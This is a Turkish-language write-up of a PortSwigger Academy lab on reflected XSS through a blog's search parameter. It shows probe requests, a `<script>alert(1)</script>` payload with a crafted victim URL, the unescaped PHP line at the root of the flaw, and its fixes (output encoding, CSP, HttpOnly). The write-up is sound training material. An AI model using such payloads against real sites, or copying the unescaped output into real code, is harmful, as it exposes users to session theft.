---
title: "Reflected XSS into HTML context with nothing encoded"
short_title: "Reflected XSS · HTML context"
slug: reflected-xss-html-context
order: 2
date: 2026-10-15
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/reflected/lab-html-context-nothing-encoded"
category: "Cross-Site Scripting"
difficulty: "Apprentice"
tags: [xss, reflected-xss, owasp-a03]
description: "Arama terimi HTML gövdesine hiçbir kodlama uygulanmadan yansıtılıyor; tek bir script etiketiyle kurbanın tarayıcısında kod çalıştırılabiliyor."
tldr:
  vuln: "`search` parametresinde reflected XSS (HTML gövde bağlamı)"
  impact: "Kurbanın oturumunda keyfi JavaScript çalıştırma: oturum hırsızlığı, kullanıcı adına işlem"
  root_cause: "Yansıtılan girdiye bağlam duyarlı çıktı kodlaması uygulanmıyor"
  fix: "HTML çıktı kodlama, otomatik kaçışlayan şablonlar ve derinlemesine savunma olarak CSP"
---

## Senaryo

Blog uygulamasının arama özelliği, aranan terimi sonuç sayfasında geri yansıtıyor. Hedef, `alert()` fonksiyonunu çağıran bir reflected XSS saldırısı gerçekleştirmek.

## Keşif

Arama formu terimi `search` parametresiyle GET isteği olarak gönderiyor:

```http
GET /?search=test HTTP/2
Host: <lab-id>.web-security-academy.net
```

Yanıtta terim, başlık içinde aynen görünüyor:

```html
<h1>0 search results for 'test'</h1>
```

## Analiz

Yansımanın hangi bağlamda olduğunu ve hangi karakterlerin kodlandığını görmek için benzersiz bir işaretleyiciyi özel karakterlerle birlikte göndermek iyi bir pratik:

```http
GET /?search=xss7f3<>"'/ HTTP/2
```

```html
<h1>0 search results for 'xss7f3<>"'/'</h1>
```

Hiçbir karakter HTML varlığına dönüştürülmemiş; yanıtta `&lt;`, `&gt;` ya da `&quot;` yok. Girdi, element içeriği bağlamında ve kodlama olmadan yansıyor. Bu da sayfaya doğrudan yeni bir element enjekte edilebileceği anlamına geliyor.

## İstismar

Element içeriği bağlamında en doğrudan payload bir `<script>` etiketi:

```html
<script>alert(1)</script>
```

```http
GET /?search=<script>alert(1)</script> HTTP/2
```

Tarayıcı yanıtı ayrıştırırken enjekte edilen etiketi sayfanın bir parçası olarak çalıştırır ve `alert` penceresi açılır. Saldırı reflected olduğu için kurbanın hazırlanmış bağlantıyı açması yeterlidir:

```text
https://<lab-id>.web-security-academy.net/?search=%3Cscript%3Ealert(1)%3C%2Fscript%3E
```

> **İPUCU** `alert()` yalnızca bir kanıttır. Chrome, çapraz kaynaklı iframe'lerde `alert()` çağrısını engellediği için bazı senaryolarda `print()` daha güvenilir bir PoC'dir. Gerçek etki; oturum belirteçlerine, kullanıcı adına yapılan işlemlere ve sayfa içeriğinin değiştirilmesine kadar uzanır.
{: .tip }

## Kök neden

Sunucu, `search` parametresini HTML çıktısına herhangi bir kodlama uygulamadan yazıyor:

```php
<h1>0 search results for '<?= $_GET['search'] ?>'</h1>
```

## Düzeltme

Veri HTML'e yazılırken bulunduğu bağlama uygun şekilde kodlanmalı. HTML gövdesi ve tırnaklı öznitelikler için `htmlspecialchars` yeterlidir:

```php
<h1>0 search results for '<?= htmlspecialchars($_GET['search'], ENT_QUOTES | ENT_HTML5, 'UTF-8') ?>'</h1>
```

Ek savunma katmanları:

- **Otomatik kaçışlayan şablon motorları** (Twig, Blade, JSX) bu hata sınıfını varsayılan olarak engeller. Ham çıktı fonksiyonları (`|raw`, `{!! !!}`, `dangerouslySetInnerHTML`) yalnızca bilinçli olarak kullanılmalı.
- **Content Security Policy**, satır içi script'leri engelleyerek bu payload'ı etkisiz kılar:

```http
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'
```

- Oturum çerezleri `HttpOnly` olarak işaretlenmeli. Bu XSS'i engellemez, ancak çerezin doğrudan okunmasını önler.

## Çıkarımlar

- XSS testinde ilk iş payload denemek değil; yansıma bağlamını ve hangi karakterlerin kodlandığını tespit etmek.
- Girdi doğrulama ile çıktı kodlama farklı şeyler. Aynı veri HTML gövdesinde, bir öznitelikte ya da bir JavaScript string'i içinde farklı kodlama gerektirir.
- CSP güçlü bir ek katman, ancak kodlama hatasını düzeltmenin yerini tutmaz.
